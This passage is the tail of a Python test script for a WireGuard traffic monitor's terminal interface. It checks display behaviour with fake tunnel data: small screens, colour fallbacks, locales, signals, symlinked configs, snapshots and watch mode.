          (False, True), (any(p.name == "aaa-first" for p in lconf().peers), "removed" in s.rstrip("\n").split("\n")[-1]))
    running_now()
    before = read(LCONF)
    s = screen(["--keys", "Dyuy"], cols=70, live=True)
    check("display, live: on a screen too small to show anything, nothing is asked and nothing is done",
          (True, True), (read(LCONF) == before, "needs at least" in s))
    wg("--dir", LIVE, "peer", "add", "wgt9", "a-very-long-name-for-one-peer")
    running_now()
    s = screen(["--keys", "/very-long\nel7M"], cols=72, live=True)
    check("display, live: what is typed at a prompt is in sight, however long the prompt",
          True, "7M_" in s.rstrip("\n").split("\n")[-1])
    wg("--dir", LIVE, "peer", "remove", "wgt9", "a-very-long-name-for-one-peer")
    running_now()
    if os.path.exists(OPTS):
        os.unlink(OPTS)
    s = screen(["--theme", "mono", "--private", "--keys", "ojjj\n"])
    saved = json.loads(read(OPTS))
    check("display: choosing one option does not make this run's --theme and --private the remembered ones",
          ("blue", "off", "bell"), (saved["theme"], saved["privacy"], saved["bell"]))
    os.unlink(OPTS)
    write(os.path.join(TMP, "zoe.conf"), "x")
    s = screen(["--keys", "azoe\nw"], 100, 30, live=True)
    check("display, live: a configuration is saved beside a file of its name, never over it",
          ("x", True, True), (read(os.path.join(TMP, "zoe.conf")), os.path.exists(os.path.join(TMP, "zoe-1.conf")),
                              "zoe-1.conf" in s.rstrip("\n").split("\n")[-1]))
    running_now()
    s = screen(["--keys", "ayan\n\n\n"], 100, 30, live=True)
    check("display, live: the Enter that made a peer, pressed again, does not take its configuration off the screen",
          True, "│PrivateKey = " in s)
    running_now()
    s = screen([], env_more={"LC_ALL": "xx_YY.UTF-8", "LANG": "xx_YY.UTF-8"})
    check("display: a locale this machine does not have is not the end of it", True, " alice " in s)
    s = screen([], live=True, sig=(1.5, signal.SIGTERM))
    check("display, live: ended from outside, it gives the terminal back and exits cleanly",
          (0, CAPS["rmcup"]), (RCODE[0], b"\x1b[?1049l" in RAW[0]))    # where there is a screen to go back to
    running_now()
    lfile, lfar = os.path.join(LIVE, "wgt9.conf"), os.path.join(TMP, "far.conf")
    os.replace(lfile, lfar)
    os.symlink(lfar, lfile)
    s = screen([], 120, 24, live=True)
    os.unlink(lfile)
    os.replace(lfar, lfile)
    check("display, live: a tunnel's file that is a symbolic link is said on the status line as it opens",
          (True, True), ("wgt9.conf is a symbolic link to" in s.rstrip("\n").split("\n")[-1], "│wgt9 " in s))
    s = screen(["--theme", "blue", "--keys", "tx"], env_more={"TERM": "xterm"})
    check("display, eight colours: the blue theme draws, and trouble (here a question) is on a red background, "
          "not red on blue", (0, True, True, False),
          (RCODE[0], s.rstrip("\n").split("\n")[-1].startswith(" Suspend alice on wg0?"),
           bool(re.search(rb"\x1b\[[0-9;]*41m", RAW[0])), bool(re.search(rb"\x1b\[(1;)?31(;44)?m", RAW[0]))))
    s = screen(["--theme", "blue"], env_more={"TERM": "vt100"})
    check("display, a terminal with no colours: the theme without is used, and nothing is asked for in colour",
          (0, True, False), (RCODE[0], "│wg0 " in s, bool(re.search(rb"\x1b\[[0-9;]*[34][0-7]m", RAW[0]))))
    if REAL_WHICH("tic"):
        few = os.path.join(TMP, "terminfo")
        os.mkdir(few)
        write(os.path.join(TMP, "few.ti"), "wgtraf-few|xterm with four colour pairs,\n\tpairs#4, use=xterm,\n")
        made = subprocess.run(["tic", "-x", "-o", few, os.path.join(TMP, "few.ti")], stdout=subprocess.PIPE,
                              stderr=subprocess.PIPE)
        if made.returncode == 0:
            s = screen(["--theme", "blue"], env_more={"TERM": "wgtraf-few", "TERMINFO": few})
            check("display, a terminal with too few colour pairs for a theme: it falls back to the theme "
                  "without, and draws", (0, True, True), (RCODE[0], "│wg0 " in s, "─ Peers by name ─" in s))
        else:
            print("skip  a terminal with too few colour pairs: tic here cannot build on its xterm")
    else:
        print("skip  a terminal with too few colour pairs: no tic here to make one")
    master, slave = pty.openpty()
    fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 24, 80, 0, 0))
    gone_env = dict(os.environ, TERM="xterm-256color", TZ="UTC", LC_ALL="C.UTF-8", PYTHONUTF8="1",
                    XDG_CONFIG_HOME=os.path.join(TMP, "config"))
    p = subprocess.Popen([sys.executable, TOOL, "monitor", "--replay", REPLAY, "--dir", M],
                         stdin=slave, stdout=slave, stderr=slave, env=gone_env)
    os.close(slave)
    until = time.time() + 1.5
    while time.time() < until:              # it draws, and what it draws is read, as a terminal would
        if select.select([master], [], [], 0.1)[0]:
            try:
                os.read(master, 65536)
            except OSError:
                break
    os.close(master)                        # and then the terminal is gone, with no signal to say so
    try:
        ended = p.wait(timeout=10)
    except subprocess.TimeoutExpired:
        p.kill()
        p.wait()
        ended = "still running"
    check("display: when its terminal goes away and no signal says so, it ends by itself", 0, ended)
    before = set(os.listdir(TMP))
    s = screen(["--snapshot-after", "2.5"], feed=[(1.2, b"\x1bOQ")])
    new = [f for f in set(os.listdir(TMP)) - before if f.startswith("wgtraf-monitor-")]
    s2 = screen(["--keys", "d", "--snapshot-after", "2.5"], feed=[(1.2, b"\x1b")])
    check("display: F2 as the escape sequence a terminal sends for it saves the screen; Esc alone is Esc",
          (1, True, True), (len(new), "Saved " in s.rstrip("\n").split("\n")[-1], "─ Peers by name ─" in s2))
    p = subprocess.run([sys.executable, TOOL, "monitor", "--replay", REPLAY, "--dir", M], stdin=subprocess.DEVNULL,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    check("display: without a terminal it says what to use instead", (1, True),
          (p.returncode, b"needs a terminal" in p.stderr))
    running_now()
    env = dict(os.environ, WGTRAF_DIR=LIVE, WG_FAKE=FAKE, PATH=BIN + os.pathsep + os.environ.get("PATH", ""), TZ="UTC")
    p = subprocess.Popen([sys.executable, TOOL, "watch", "--interval", "0.3"], stdout=subprocess.PIPE,
                         stderr=subprocess.PIPE, env=env, universal_newlines=True)
    time.sleep(1.5)
    write(os.path.join(FAKE, "dump"), read(os.path.join(FAKE, "dump")).replace(":4000", ":4001"))
    time.sleep(1.5)
    p.send_signal(signal.SIGTERM)
    out, err = p.communicate(timeout=20)
    check("watch, live: follows the running tunnel, prints what happens, and ends cleanly when told to",
          (0, True), (p.returncode, " roam " in out and ":4000 -> " in out))

shutil.rmtree(TMP, ignore_errors=True)
print("\n%d passed, %d failed" % (passed, failed))
sys.exit(1 if failed else 0)
